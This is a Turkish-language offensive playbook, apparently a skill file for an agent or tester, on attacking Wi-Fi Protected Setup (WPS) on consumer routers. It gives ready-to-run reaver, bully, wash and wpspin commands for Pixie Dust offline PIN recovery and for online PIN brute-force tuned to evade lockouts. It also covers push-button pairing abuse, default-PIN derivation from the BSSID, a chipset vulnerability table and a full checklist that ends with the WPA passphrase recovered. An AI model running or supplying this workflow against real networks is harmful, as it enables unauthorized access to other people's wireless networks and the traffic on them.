---
name: offensive-wps
description: "WPS (Wi-Fi Protected Setup) PIN saldırı metodolojisi — savunmasız yonga setlerine (Ralink, Realtek, Broadcom, MediaTek) yönelik Pixie Dust çevrimdışı saldırısı, reaver/bully ile çevrimiçi PIN kaba kuvvet (brute-force) saldırıları, kilitleme (lockout) yönetimi, zaman penceresi atlatması, WPS bas-bağlan (PBC) güvenlik pencereleri ve PIN'den PSK anahtarı türetme. Hedef SOHO modeminde WPS açık olduğunda kullanılır — tüketici ISP modemlerinde yaygın olarak varsayılan açık gelir."
---

# WPS PIN Saldırıları

WPS, M3/M4 mesaj değişimi üzerinden 8 basamaklı bir PIN'i ağın PSK parolasına dönüştürür. PIN, 4 basamak + 3 basamak olarak iki yarıya bölünmüştür (8. basamak kontrol toplamıdır / checksum); bu da toplamda yalnızca 11.000 olası kombinasyon anlamına gelir. Savunmasız yonga setlerinde ise **Pixie Dust** saldırısı ile tek bir çevrimiçi deneme bile yapmadan çevrimdışı olarak saniyeler içinde PIN elde edilir.

## Hızlı İş Akışı

1. WPS açık olan AP'leri tespit edin (işaretçi çerçevelerinde WPS IE arayın)
2. Önce **Pixie Dust** yöntemini deneyin — çevrimdışıdır, tespit edilemez ve çalıştığında anında sonuç verir
3. Yonga seti savunmasız değilse, çevrimiçi kaba kuvvet (brute-force) uygulanabilirliğini inceleyin (kilitleme politikası)
4. Çevrimiçi brute-force yöntemini yalnızca son çare olarak (yavaş ve tespit edilebilir olduğunu bilerek) kullanın

---

## Tespit (Detection)

```bash
# wash — özel WPS tarama aracı
sudo wash -i wlan0mon

# Veya WPS sütununu gösteren airodump-ng
sudo airodump-ng wlan0mon --wps
```

Çıktı şunları içerir: WPS sürümü (1.0 / 2.0), Kilitli (Locked) durumu, Yapılandırılmış/Yapılandırılmamış durumu ve üretici bilgisi.

WPS 2.0 kilitleme zorunluluğu getirmiştir; ancak birçok ev modemi bunu "3 başarısız denemeden sonra 60 saniye kilitle" şeklinde uygular — bu da aralıklı beklenerek aşılabilir.

## Pixie Dust (Çevrimdışı Saldırı)

Pixie Dust saldırısı, WPS uygulayan yonga setlerindeki zayıf rastgele sayı (nonce) üretimini suistimal eder. Saldırı, yalnızca tek bir WPS el sıkışmasını (M1-M4) yakalar ve ardından PIN'i çevrimdışı hesaplar.

```bash
# reaver ile Pixie Dust modu (-K 1)
sudo reaver -i wlan0mon -b AA:BB:CC:DD:EE:FF -K 1 -vvv

# bully alternatifi (-d)
sudo bully -b AA:BB:CC:DD:EE:FF -d -v 3 wlan0mon
```

| Yonga Seti | Savunmasız mı? |
|---|---|
| Ralink (RT serisi) | Evet — eski D-Link, TP-Link, Edimax modellerinin çoğu |
| Realtek (RTL8xxx) | Evet — birçok TRENDnet, Belkin cihazı |
| Broadcom (eski bellenimler) | Çoğunlukla evet — belirli model ve firmware sürümleri |
| MediaTek (belirli revizyonlar) | Karışık |
| Atheros | Çoğunlukla yamalanmıştır |

Başarılı olduğunda:

```
[Pixie-Dust] WPS PIN: 12345670
[Pixie-Dust] WPA PSK: GercekWi-FiParolasi
[Pixie-Dust] AP SSID: EvAgi
```

PIN elde edildiğinde M7 mesajı üzerinden doğrudan WPA PSK parolası çözülür — ilave parola kırmaya gerek kalmaz.

## Çevrimiçi PIN Kaba Kuvvet (Brute-Force)

Pixie Dust başarısız olduğunda başvurulan yöntemdir. Ardışık PIN'lerle EAPOL-Start → M1 → M2 → M3 denemeleri gönderilir.

```bash
# reaver çevrimiçi modu (varsayılan)
sudo reaver -i wlan0mon -b AA:BB:CC:DD:EE:FF \
  -L -N -d 15 -t 30 -T .5 -r 3:30 -vv

# Parametreler:
# -L : kilitleme uyarılarını yok say ve devam et
# -N : NACK paketleri gönderme
# -d 15 : denemeler arası 15 saniye bekle
# -r 3:30 : her 3 denemede bir 30 saniye mola ver
```

### Kilitleme (Lockout) Yönetimi

Modern AP'ler birkaç başarısız PIN denemesinden sonra WPS'i kilitler:
- **Bekleme stratejisi:** Birçok modem 60–600 saniye sonra kilidi otomatik kaldırır. `-r` parametresi buna göre ayarlanmalıdır.
- **Zaman Tahmini:** 11.000 deneme gecikmelerle birlikte en iyi ihtimalle 4 saat, gerçekte 12–24 saat sürer. Pixie Dust varsa dakikalar içinde sonuç verir; bu nedenle her zaman önce Pixie Dust denenmelidir.

## Bas-Bağlan (Push-Button - PBC) Yöntemi

Kullanıcı modem üzerindeki WPS butonuna bastıktan sonra 120 saniyelik bir bağlantı penceresi açılır. Bu pencere sırasında bağlanan her istemci PIN girmeden eşleşir. Bazı hatalı modemlerde PBC penceresi sürekli açık kalır:

```bash
# PBC eşleştirme denemesi tetikleme
sudo reaver -i wlan0mon -b AA:BB:CC:DD:EE:FF -p '00000000' -P
```

## BSSID'den Varsayılan PIN Hesaplama

Bazı üreticiler WPS PIN'ini MAC adresinden bilinen algoritmalarla türetir:

```bash
# BSSID'den olası PIN'leri hesaplama
wpspin --bssid AA:BB:CC:DD:EE:FF
```

## Doğrulama Kontrol Listesi

```bash
# 1. Monitör modunu aç
sudo airmon-ng check kill && sudo airmon-ng start wlan0

# 2. WPS açık AP'leri tara
sudo wash -i wlan0mon

# 3. Önce Pixie Dust yöntemini dene
sudo reaver -i wlan0mon -b <BSSID> -K 1 -vvv

# 4. Başarısız olursa üreticiye özel PIN adaylarını dene
wpspin --bssid <BSSID> | head -10

# 5. Son çare olarak gecikmeli çevrimiçi brute-force başlat
sudo reaver -i wlan0mon -b <BSSID> -L -N -d 15 -t 30 -r 3:30 -vv
```

---

## Temel Referanslar

- pixiewps: github.com/wiire-a/pixiewps
- reaver: github.com/t6x/reaver-wps-fork-t6x
- bully: github.com/aanarchyy/bully
- Pixie Dust Saldırısı (Dominique Bongard, 2014)
- Kaynak: https://github.com/SnailSploit/offensive-checklist/blob/main/wireless.md
